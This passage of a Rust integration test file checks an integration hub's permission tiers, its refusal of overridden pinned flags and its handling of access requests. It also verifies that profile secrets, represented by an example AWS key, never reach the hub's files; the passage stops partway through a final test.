async fn a_manifests_levels_hold_every_choke_point_and_a_legacy_connection_too() {
    let mut w = World::open_with("integrations-proxy-levels", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE], Runs::Laptop, |hub, plugins, studio| {
        // Before the catalog knew them: no levels kept, a standard profile
        // and grant on a store's read-only tool, and a read-only grant on a
        // standard-only one.
        let mut client = hub.client();
        for (id, own, given) in [("storefront", "standard", "standard"), ("studio3d", "standard", "read_only")] {
            // Levels a client sends for one the catalog does not hold are cleared.
            client.done("integration.connect", json!({ "integration_id": id, "default_node": studio, "capability_tiers": ["admin"] }));
            let signed = client.created("integration.profile_add", json!({ "integration_id": id, "name": "Shop", "slug": "shop", "account_label": "octo", "capability_tier": own }));
            hub.signed_in(&signed);
            client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": id, "all_profiles": true, "max_capability_tier": given }));
        }
        // A standard-only tool with a legacy read-only profile beside a standard one.
        client.done("integration.connect", json!({ "integration_id": "modeler", "default_node": studio }));
        let signed = client.created("integration.profile_add", json!({ "integration_id": "modeler", "name": "Old", "slug": "old", "account_label": "octo", "capability_tier": "read_only" }));
        hub.signed_in(&signed);
        let signed = client.created("integration.profile_add", json!({ "integration_id": "modeler", "name": "New", "slug": "new", "account_label": "octo", "capability_tier": "standard" }));
        hub.signed_in(&signed);
        client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "modeler", "all_profiles": true, "max_capability_tier": "standard" }));
        drop(client);
        levelled(plugins, "storefront", &["read_only"], Some(json!([["store", "info"]])));
        levelled(plugins, "ledger", &["read_only"], None);
        levelled(plugins, "studio3d", &["standard"], None);
        levelled(plugins, "modeler", &["standard"], None);
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    let kept = w.client.get("rows", json!({ "kind": "integration_connection" }));
    let legacy = kept.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == "storefront").cloned().unwrap();
    assert_eq!(legacy["row"]["capability_tiers"], json!(["read_only"]), "kept before the record kept levels, brought to the manifest's at the start: {legacy}");
    let kept = w.client.get("rows", json!({ "kind": "integration_profile" }));
    let own = |id: &str, slug: &str| kept.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == id && r["row"]["slug"] == slug).map(|r| r["row"]["capability_tier"].clone()).unwrap();
    assert_eq!((own("storefront", "shop"), own("modeler", "old")), (json!("read_only"), json!("read_only")), "held down, and never raised to a level offered");

    // A legacy connection, standard profile and grant: said and run as read-only.
    let call = w.call("integration_catalog", json!({ "query": "storefront" })).await;
    let listed: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(listed["integrations"][0]["usable"][0]["tier"], "read_only", "{listed}");
    let call = w.call(EXEC_TOOL, json!({ "integration": "storefront", "args": ["store", "info"] })).await;
    let order = w.studio_runs("Demo store\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["store", "info"]));
    assert_eq!(w.result(&call).await.error, None);
    let refused = w.refused(EXEC_TOOL, json!({ "integration": "storefront", "args": ["hydrogen", "init", "demo"] })).await;
    assert!(refused.contains("read-only"), "the read-only list holds: {refused}");

    // A legacy read-only profile beside a standard one: never offered, never
    // makes a call name one; the standard one is picked.
    let call = w.call("integration_catalog", json!({ "query": "modeler" })).await;
    let listed: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(listed["integrations"][0]["usable"], json!([{ "profile": "new", "name": "New", "tier": "standard" }]), "{listed}");
    let call = w.call(EXEC_TOOL, json!({ "integration": "modeler", "args": ["repo", "view"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.profile, "new");
    assert_eq!(w.result(&call).await.error, None);
    let hidden = w.refused(EXEC_TOOL, json!({ "integration": "modeler", "profile": "old", "args": ["repo", "view"] })).await;
    assert!(!hidden.contains("name one"), "{hidden}");

    // A standard-only one with a legacy read-only grant: nothing to use.
    let call = w.call("integration_catalog", json!({ "query": "studio3d" })).await;
    let listed: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(listed["integrations"][0]["usable"], json!([]), "{listed}");
    let refused = w.refused(EXEC_TOOL, json!({ "integration": "studio3d", "args": ["repo", "view"] })).await;
    assert!(refused.contains("below every level"), "{refused}");
    // Asked for, a level it does not offer is refused before any card; none
    // named is the most it offers (its only level here).
    let said = w.refused("integration_request_access", json!({ "integration": "studio3d", "reason": "Render the part", "tier": "read_only" })).await;
    assert!(said.contains("offers only standard"), "{said}");
    let call = w.call("integration_request_access", json!({ "integration": "studio3d", "reason": "Render the part" })).await;
    let asked: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(asked["tier"], "standard", "{asked}");
    let requests = w.client.get("rows", json!({ "kind": "integration_access_request" }));
    let request = requests.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == "studio3d").cloned().unwrap();
    assert_eq!(request["row"]["requested_tier"], "standard", "{request}");
    w.client.done("integration.resolve_access_request", json!({ "request": request["row"]["id"], "decision": "grant_to_project" }));
    let call = w.call(EXEC_TOOL, json!({ "integration": "studio3d", "args": ["repo", "view"] })).await;
    w.studio_runs("ok\n").await;
    assert_eq!(w.result(&call).await.error, None);
    // The member's own commands: never a level it does not offer.
    let refused = refusal(w.client.cmd("integration.profile_add", json!({ "integration_id": "studio3d", "name": "Viewer", "capability_tier": "read_only" })).unwrap_err());
    assert!(refused.contains("offers only standard"), "{refused}");
    let refused = refusal(w.client.cmd("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "studio3d", "all_profiles": true, "max_capability_tier": "read_only" })).unwrap_err());
    assert!(refused.contains("offers only standard"), "{refused}");
    let viewer = w.client.created("integration.profile_add", json!({ "integration_id": "studio3d", "name": "Viewer" }));
    w.hub.signed_in(&viewer);
    let rows = w.client.get("rows", json!({ "kind": "integration_profile" }));
    let row = rows.as_array().unwrap().iter().find(|r| r["row"]["id"] == viewer.as_str()).cloned().unwrap();
    assert_eq!(row["row"]["capability_tier"], "standard", "{row}");

    // The store's tool, by the member: never standard, read-only when left out.
    let refused = refusal(w.client.cmd("integration.profile_add", json!({ "integration_id": "storefront", "name": "Admin", "capability_tier": "standard" })).unwrap_err());
    assert!(refused.contains("offers only read_only"), "{refused}");
    let shop = row_id(&w.client.get("rows", json!({ "kind": "integration_profile" })), "storefront", "shop");
    let refused = refusal(w.client.cmd("integration.profile_update", json!({ "profile": shop, "capability_tier": "admin" })).unwrap_err());
    assert!(refused.contains("offers only read_only"), "{refused}");
    let refused = refusal(w.client.cmd("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "storefront", "profiles": [{ "profile": shop, "max_capability_tier": "standard" }] })).unwrap_err());
    assert!(refused.contains("offers only read_only") && refused.contains(&format!("profile {shop}")), "names the grant refused: {refused}");
    let said = w.refused("integration_request_access", json!({ "integration": "storefront", "reason": "Scaffold the theme", "tier": "standard" })).await;
    assert!(said.contains("offers only read_only"), "{said}");
    // None named: the most it offers (its only level here).
    let call = w.call("integration_request_access", json!({ "integration": "storefront", "reason": "Read the orders" })).await;
    let asked: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(asked["tier"], "read_only", "{asked}");
    // Where it offers every level, none named is the most: admin.
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    let call = w.call("integration_request_access", json!({ "integration": "aws", "reason": "List the buckets" })).await;
    let asked: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(asked["tier"], "admin", "{asked}");

    // A place's grant of a named profile, its level left out: held to the
    // profile's own, never refused past it (Review 1 P2-1); said outright
    // past it, still refused.
    w.client.done("integration.connect", json!({ "integration_id": "github", "default_node": studio }));
    for (slug, own) in [("std", "standard"), ("adm", "admin"), ("ro", "read_only")] {
        // Signed in, as a check that passed would leave it (a new profile
        // starts unchecked, not usable).
        let made = w.client.created("integration.profile_add", json!({ "integration_id": "github", "name": format!("GitHub {slug}"), "slug": slug, "account_label": "octo", "capability_tier": own }));
        w.hub.signed_in(&made);
    }
    let rows = w.client.get("rows", json!({ "kind": "integration_profile" }));
    let (std, adm, ro) = (row_id(&rows, "github", "std"), row_id(&rows, "github", "adm"), row_id(&rows, "github", "ro"));
    // An agent asking for the standard profile with no level named is told
    // the level the record keeps the request at, never the default (m5).
    let asked = w.answered("integration_request_access", json!({ "integration": "github", "profile": "std", "reason": "List the pull requests" })).await;
    assert_eq!(asked["tier"], "standard", "{asked}");
    for (id, own) in [(&std, "standard"), (&adm, "admin"), (&ro, "read_only")] {
        w.client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "github", "profiles": [{ "profile": id }] }));
        let policies = w.client.get("rows", json!({ "kind": "integration_access" }));
        let policy = policies.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == "github").cloned().unwrap();
        assert_eq!((policy["row"]["profiles"][0]["profile"].clone(), policy["row"]["profiles"][0]["max_capability_tier"].clone()), (json!(id), json!(own)), "{policy}");
    }
    let refused = refusal(w.client.cmd("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "github", "profiles": [{ "profile": std, "max_capability_tier": "admin" }] })).unwrap_err());
    assert!(refused.contains("past its own tier"), "{refused}");

    let reader = w.client.created("integration.profile_add", json!({ "integration_id": "storefront", "name": "Reader" }));
    w.hub.signed_in(&reader);
    let rows = w.client.get("rows", json!({ "kind": "integration_profile" }));
    let row = rows.as_array().unwrap().iter().find(|r| r["row"]["id"] == reader.as_str()).cloned().unwrap();
    assert_eq!(row["row"]["capability_tier"], "read_only", "left out: the most it offers (its only level): {row}");
    w.client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "storefront", "all_profiles": true }));
    let policies = w.client.get("rows", json!({ "kind": "integration_access" }));
    let policy = policies.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == "storefront").cloned().unwrap();
    assert_eq!(policy["row"]["max_capability_tier"], "read_only", "{policy}");

    // A read-only tool with no list, connected now: its levels kept, and
    // everything it offers runs as before.
    w.client.done("integration.connect", json!({ "integration_id": "ledger", "default_node": studio, "capability_tiers": ["admin"] }));
    let kept = w.client.get("rows", json!({ "kind": "integration_connection" }));
    let ledger = kept.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == "ledger").cloned().unwrap();
    assert_eq!(ledger["row"]["capability_tiers"], json!(["read_only"]), "the catalog's, never the client's: {ledger}");
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "ledger", "name": "Books", "slug": "books", "account_label": "octo" }));
    w.hub.signed_in(&signed);
    w.client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "ledger", "all_profiles": true, "max_capability_tier": null }));
    let call = w.call(EXEC_TOOL, json!({ "integration": "ledger", "args": ["anything", "at", "all"] })).await;
    w.studio_runs("ok\n").await;
    assert_eq!(w.result(&call).await.error, None);
    let call = w.call("integration_catalog", json!({ "query": "ledger" })).await;
    let listed: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(listed["integrations"][0]["usable"][0]["tier"], "read_only", "{listed}");
    let _ = (&w.hub, &w.laptop_id);
}

/// `itm_01M9QGEQP5P0TT8NQ9RTFZW91Q`: a level's pins (`runtime.tier_runtime`)
/// and the flags pill passes itself ride the order to the hosting machine:
/// a read-only call carries its pinned flag after the profile's words and
/// its pinned variable among the defaults, and the node is sent the
/// implicit blocked flags (the pinned one, the profile's own) to check
/// again; a standard call carries neither pin; a caller's copy of either
/// flag is refused before any machine is asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_levels_pins_and_the_profiles_own_flag_ride_the_order_to_the_node() {
    let mut w = World::open_with("integrations-proxy-tier-pins", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE], Runs::Laptop, |hub, plugins, _studio| {
        levelled(plugins, "pinned", &["read_only", "standard", "admin"], Some(json!([["repo", "view"]])));
        let at = plugins.join("integrations").join("pinned").join("pill-plugin.json");
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(&at).unwrap()).unwrap();
        manifest["runtime"]["tier_runtime"] = json!({ "read_only": { "args": ["--mode=read"], "env": { "PINNED_READONLY": "1" } } });
        manifest["profiles"]["config_dir_flag"] = json!("--config-dir");
        std::fs::write(&at, manifest.to_string()).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("pinned", &studio, Some(("Work", "work")), "read_only").unwrap();

    let call = w.call(EXEC_TOOL, json!({ "integration": "pinned", "args": ["repo", "view"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["repo", "view"]));
    assert_eq!(run.prefix_args, words(&["--mode=read"]), "the level's flag, ahead of the caller's words");
    assert_eq!(run.env_defaults.get("PINNED_READONLY").map(String::as_str), Some("1"));
    for flag in ["--mode", "--config-dir"] {
        assert!(run.blocked_flags.iter().any(|rule| rule.flag == flag && rule.subcommand.is_none()), "the node checks {flag} again: {:?}", run.blocked_flags);
    }
    assert_eq!(w.result(&call).await.error, None);

    for caller in [json!(["--mode=write", "repo", "view"]), json!(["repo", "view", "--config-dir", "other"])] {
        let refused = w.refused(EXEC_TOOL, json!({ "integration": "pinned", "args": caller })).await;
        assert!(refused.contains("--mode") || refused.contains("--config-dir"), "{refused}");
    }

    // Standard: neither pin, the implicit flags still held.
    w.grant("pinned", "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": "pinned", "args": ["repo", "view"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.prefix_args.is_empty(), "{:?}", run.prefix_args);
    assert!(!run.env_defaults.contains_key("PINNED_READONLY"));
    assert!(run.blocked_flags.iter().any(|rule| rule.flag == "--mode"), "a pinned flag is no caller's at any level");
    assert_eq!(w.result(&call).await.error, None);
    let _ = (&w.hub, &w.laptop_id);
}

/// A request kept before the manifest's levels were known, for one it does
/// not offer, on a connection that keeps none: the member cannot grant it
/// (the record would mint a grant below them), only deny it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_legacy_request_below_the_manifests_levels_is_never_granted() {
    let mut w = World::open("integrations-proxy-legacy-request", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    // Before the catalog knows it: no levels kept, and a read-only request open.
    w.client.done("integration.connect", json!({ "integration_id": "studio3d", "default_node": studio }));
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "studio3d", "name": "Shop", "slug": "shop", "account_label": "octo", "capability_tier": "standard" }));
    w.hub.signed_in(&signed);
    let call = w.call("integration_request_access", json!({ "integration": "studio3d", "reason": "Look at the part", "tier": "read_only" })).await;
    let asked = w.result(&call).await;
    assert_eq!(asked.error, None, "{asked:?}");
    let requests = w.client.get("rows", json!({ "kind": "integration_access_request" }));
    let request = requests.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == "studio3d").cloned().unwrap();
    assert_eq!((request["row"]["requested_tier"].clone(), request["row"]["state"].clone()), (json!("read_only"), json!("open")), "{request}");
    let id = request["row"]["id"].as_str().unwrap().to_owned();

    // The manifest arrives (an upgrade): standard alone.
    let plugins = w._scratch.dir.join("plugins");
    w.hub.stop();
    levelled(&plugins, "studio3d", &["standard"], None);
    w.hub.start_again();

    let refused = w.client.cmd("integration.resolve_access_request", json!({ "request": id, "decision": "grant_to_project" })).unwrap_err();
    assert_eq!(refused["rejected"]["why"], "conflict", "{refused}");
    assert!(refusal(refused).contains("offers only standard"));
    let refused = w.client.cmd("integration.resolve_access_request", json!({ "request": id, "decision": "allow_once" })).unwrap_err();
    assert_eq!(refused["rejected"]["why"], "conflict", "{refused}");
    // Nothing was given; denying still answers it.
    let policies = w.client.get("rows", json!({ "kind": "integration_access" }));
    assert!(!policies.to_string().contains("studio3d"), "{policies}");
    w.client.done("integration.resolve_access_request", json!({ "request": id, "decision": "deny" }));
    let requests = w.client.get("rows", json!({ "kind": "integration_access_request" }));
    let request = requests.as_array().unwrap().iter().find(|r| r["row"]["id"] == id.as_str()).cloned().unwrap();
    assert_eq!(request["row"]["state"], "answered", "{request}");
}

/// A profile's id by its integration and slug, from `rows`.
fn row_id(rows: &Value, integration: &str, slug: &str) -> String {
    rows.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == integration && r["row"]["slug"] == slug).and_then(|r| r["row"]["id"].as_str()).unwrap().to_owned()
}

/// Every file under `dir` that holds `needle`, as bytes.
fn files_holding(dir: &Path, needle: &str) -> Vec<PathBuf> {
    let mut found = Vec::new();
    let mut folders = vec![dir.to_path_buf()];
    while let Some(folder) = folders.pop() {
        for entry in std::fs::read_dir(&folder).into_iter().flatten().flatten() {
            let path = entry.path();
            match entry.file_type() {
                Ok(kind) if kind.is_dir() => folders.push(path),
                Ok(kind) if kind.is_file() && std::fs::read(&path).is_ok_and(|bytes| bytes.windows(needle.len()).any(|window| window == needle.as_bytes())) => found.push(path),
                _ => {}
            }
        }
    }
    found
}

/// Wave B-API: the owner sets an integration up from Settings through the
/// hub alone: the catalog and each machine's capabilities read, a
/// profile's values checked against its manifest when saved, its program
/// installed, its secrets kept on its machine (by variable, the value
/// travelling once, over the node's line, and nowhere else: no file of the
/// hub's ever holds it), told present and forgotten, its sign-in checked
/// and a setup command run there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_owner_sets_an_integration_up_through_the_hub_and_no_secret_is_kept_there() {
    let mut w = World::open("integrations-proxy-wave-b", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let read = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": name, "args": args })))
    };

    // The catalog, and what each machine can do.
    let catalog = read(&w, "integration.catalog", json!({})).await.unwrap().unwrap();
    let ids: Vec<&str> = catalog["entries"].as_array().unwrap().iter().map(|entry| entry["id"].as_str().unwrap()).collect();
    assert_eq!(ids, ["aws", "better-stack", "contabo", "docker", "github", "gitlab", "stripe-link", "your-browser"], "sorted by id");
    let caps = &catalog["node_capabilities"];
    assert_eq!(caps[&studio], json!({ "sandboxes_integrations": true, "sandboxes_offline_integrations": true, "egress_confinement": true, "exec_helpers": false, "egress_ports": false, "unix_sockets": false, "confinement_tier": null, "profiles_v2": true, "custom_plugins": false, "telegram_auth": false, "telegram_default_app": false, "local_signin_adopt": false, "os": caps[&studio]["os"], "online": true }));
    assert_eq!(catalog["plugins"], json!([]), "always said, so a screen knows this hub lists plugins");
    assert_eq!(caps[&w.laptop_id]["egress_confinement"].as_bool(), Some(false));
    assert_eq!((caps[&w.laptop_id]["sandboxes_integrations"].as_bool(), caps[&w.laptop_id]["profiles_v2"].as_bool()), (Some(false), Some(false)));
    // Asked for what each machine can do alone (a machine back up, the line open again): that, and no manifest or plugin.
    let only = read(&w, "integration.catalog", json!({ "only": "node_capabilities" })).await.unwrap().unwrap();
    assert_eq!(only, json!({ "only": "node_capabilities", "node_capabilities": catalog["node_capabilities"].clone() }), "the same word on each machine, said to be that alone");
    // Any other `only` is read as nothing, as a hub from before reads it: the whole catalog.
    for other in [json!("plugins"), json!(""), json!(true), json!(null)] {
        let whole = read(&w, "integration.catalog", json!({ "only": other.clone() })).await.unwrap().unwrap();
        assert_eq!(whole, catalog, "`only: {other}` answers in full");
    }

    // A profile's values, checked against its manifest when saved.
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    let refused = w.client.cmd("integration.profile_add", json!({ "integration_id": "aws", "name": "Bad", "slug": "bad", "fields": { "bogus": "x" } })).unwrap_err();
    assert!(refused.to_string().contains("not a field"), "{refused}");
    let refused = w.client.cmd("integration.profile_add", json!({ "integration_id": "aws", "name": "Bad", "slug": "bad", "provider": "nope" })).unwrap_err();
    assert!(refused.to_string().contains("ways in"), "{refused}");
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "aws", "name": "Work", "slug": "work", "fields": { "access_key_id": "AKIAEXAMPLE" } }));
    w.hub.signed_in(&work);
    let refused = w.client.cmd("integration.profile_update", json!({ "profile": work, "fields": { "access_key_id": "AKIA\nX" } })).unwrap_err();
    assert!(refused.to_string().contains("control character"), "{refused}");
    w.client.done("integration.profile_update", json!({ "profile": work, "name": "Work account" }));

    // Its program installed on the studio, as the manifest pins it.
    let asked = cmd(&w, "integration.install", json!({ "integration_id": "aws", "node_id": studio }));
    let order = w.studio_answers(IntegrationResult::Installed { installed: true, version: Some("2.43.7".into()), reason: None }).await;
    let IntegrationOp::Install { install } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!((install.plugin_id.as_str(), install.version.as_deref()), ("dev.pill.aws", Some("2.43.7")));
    assert!(matches!(&install.step, InstallStep::Download { assets, .. } if assets.contains_key("linux_x86_64")), "{:?}", install.step);
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_installed", "ok": true, "installed": true, "version": "2.43.7" }));

    // Its secrets, kept on the studio by variable.
    const SECRET: &str = "wJalrXUtnFEMI-K7MDENG-bPxRfiCYEXAMPLEKEY";
    let refused = cmd(&w, "integration.profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "secrets": { "not_a_secret": "x" } })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not a secret"), "{refused}");
    let asked = cmd(&w, "integration.profile_secret_set", json!({ "integration_id": "aws", "profile_id": work, "secrets": { "secret_access_key": SECRET } }));
    let order = w.studio_answers(IntegrationResult::SecretsSaved { saved: vec!["AWS_SECRET_ACCESS_KEY".into()] }).await;
    let IntegrationOp::ProfileSecretSet { integration_id, profile, secrets, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!((integration_id.as_str(), profile.as_str()), ("aws", "work"));
    assert_eq!(secrets.0.get("AWS_SECRET_ACCESS_KEY").map(String::as_str), Some(SECRET), "by variable, to the studio alone");
    assert!(!format!("{:?}", order.op).contains(SECRET), "an order never prints a secret");
    let saved = asked.await.unwrap().unwrap();
    assert_eq!(saved["output"], json!({ "kind": "integration_secrets_saved", "ok": true, "saved_keys": ["secret_access_key"] }));
    assert!(!saved.to_string().contains(SECRET));

    // Told present, never their values.
    let asked = read(&w, "integration.profile_secrets_status", json!({ "integration_id": "aws", "profile_id": "work" }));
    let order = w.studio_answers(IntegrationResult::SecretsStatus { present: vec!["AWS_SECRET_ACCESS_KEY".into()] }).await;
    assert!(matches!(&order.op, IntegrationOp::ProfileSecretsStatus { profile, .. } if profile == "work"));
    assert_eq!(asked.await.unwrap().unwrap(), json!({ "keys": { "secret_access_key": true, "session_token": false } }));

    // Its sign-in checked, and a setup command run there.
    let asked = cmd(&w, "integration.profile_test", json!({ "integration_id": "aws", "profile_id": "work" }));
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    let IntegrationOp::Probe { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["sts", "get-caller-identity", "--region", "us-east-1", "--output", "json"]));
    assert_eq!(run.profile_env.get("AWS_ACCESS_KEY_ID").map(String::as_str), Some("AKIAEXAMPLE"), "its non-secret values travel");
    let tested = asked.await.unwrap().unwrap();
    assert_eq!((tested["output"]["kind"].as_str(), tested["output"]["ok"].as_bool()), (Some("integration_tested"), Some(true)));
    // The check is kept on the profile: signed in, and when it was tested.
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert!(row["last_tested_at"].as_u64().is_some_and(|at| at > 0) && row["auth_state"] == "ok", "{row}");
    // Its program not found there (not installed yet): when it was tested
    // is kept, and it is said missing (`missing_binary`, IH-1), never
    // "Signed out" (Track 1b R1).
    let tested_at = row["last_tested_at"].as_u64().unwrap();
    std::thread::sleep(Duration::from_millis(5));
    let asked = cmd(&w, "integration.profile_test", json!({ "integration_id": "aws", "profile_id": "work" }));
    w.studio_answers(IntegrationResult::Probed { found: false, ok: false, reason: Some("aws is not installed on this machine".into()) }).await;
    let tested = asked.await.unwrap().unwrap();
    assert_eq!((tested["output"]["ok"].as_bool(), tested["output"]["error"].as_str()), (Some(false), Some("aws is not installed on this machine")), "{tested}");
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert_eq!((row["auth_state"].as_str(), row["auth_reason"].as_str()), (Some("missing_binary"), Some("aws is not installed on this machine")), "{row}");
    assert!(row["last_tested_at"].as_u64().is_some_and(|at| at > tested_at), "{row}");
    // The owner's `probe` step is the same check: the test, then its
    // cleanup or the site's own check (Review 1 P2-1), never a bare run.
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "aws", "profile_id": "work", "step": "probe" }));
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: false, reason: Some("its test failed: ExpiredToken".into()) }).await;
    assert!(matches!(&order.op, IntegrationOp::Probe { run, .. } if run.argv[0] == "sts"), "{:?}", order.op);
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_owner_step", "ok": false, "exit_code": 1, "error": "its test failed: ExpiredToken" }));
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert_eq!((row["auth_state"].as_str(), row["auth_reason"].as_str()), (Some("expired"), Some("its test failed: ExpiredToken")), "{row}");
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "aws", "profile_id": "work", "step": "login" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("login_args"), "{refused}");

    // Forgotten by name.
    let asked = cmd(&w, "integration.profile_secret_clear", json!({ "integration_id": "aws", "profile_id": "work", "keys": ["secret_access_key"] }));
    let order = w.studio_answers(IntegrationResult::SecretsCleared { cleared: vec!["AWS_SECRET_ACCESS_KEY".into()] }).await;
    assert!(matches!(&order.op, IntegrationOp::ProfileSecretClear { keys, .. } if keys == &words(&["AWS_SECRET_ACCESS_KEY"])));
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_secrets_cleared", "ok": true, "cleared_keys": ["secret_access_key"] }));

    // A machine from before Wave B is told to update; nothing is sent it.
    let refused = cmd(&w, "integration.install", json!({ "integration_id": "aws", "node_id": w.laptop_id })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("update this machine"), "{refused}");

    // A profile that inherits the connection's machine is never set up on
    // another (Review 1 Minor 6).
    let refused = cmd(&w, "integration.profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "node_id": w.laptop_id, "secrets": { "secret_access_key": "x" } })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("another machine"), "{refused}");

    // Removed, the profile is wiped off its machine: its secrets and its
    // folder, so the same slug added again starts clean. The wipe runs on
    // its own (Track 1b R3): the removal is answered while the studio has
    // not answered its wipe yet, and never waits on it.
    let remove = |w: &World, id: &'static str, profile: String| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.ask(json!({ "do": "command", "id": id, "name": "integration.profile_remove", "args": { "profile": profile } })))
    };
    let removed = tokio::time::timeout(Duration::from_secs(10), remove(&w, "remove-work", work.clone())).await.expect("answered without waiting on its machine").unwrap();
    assert_eq!((removed["ok"].as_bool(), removed["result"]["output"]["kind"].as_str()), (Some(true), Some("done")), "{removed}");
    let order = tokio::time::timeout(QUICK, w.studio.until("the wipe", order_of)).await.expect("the wipe is sent");
    assert_eq!(order.op, IntegrationOp::ProfileWipe { integration_id: "aws".into(), profile: "work".into() });
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::ProfileWiped { removed_secrets: true, removed_profile_dir: true, left: None } })).await;
    // The same command again (a replay), or one that removes nothing: no
    // second wipe.
    let again = remove(&w, "remove-work", work.clone()).await.unwrap();
    assert_eq!(again["ok"].as_bool(), Some(true), "{again}");
    let gone = remove(&w, "remove-work-again", work.clone()).await.unwrap();
    assert_ne!(gone["result"]["output"]["kind"].as_str(), Some("done"), "{gone}");
    assert!(tokio::time::timeout(Duration::from_millis(700), w.studio.until("another wipe", order_of)).await.is_err(), "nothing is wiped again");

    // No file of the hub's, its record and its log included, holds the secret.
    assert_eq!(files_holding(&w._scratch.dir, SECRET), Vec::<PathBuf>::new());
}

/// Track 1b R2: a profile of an integration with more than one way in is
/// checked under its own way in, never passed for want of a test; the
/// owner's `probe` with no profile checks under the way in it names, and
/// refuses one unknown or none.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_check_runs_under_its_way_in_and_never_passes_for_want_of_one() {
    let mut w = World::open("integrations-proxy-ways", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    w.client.done("integration.connect", json!({ "integration_id": "gitlab", "default_node": studio }));
    // Never checked (its `last_tested_at` stays empty below): left unchecked.
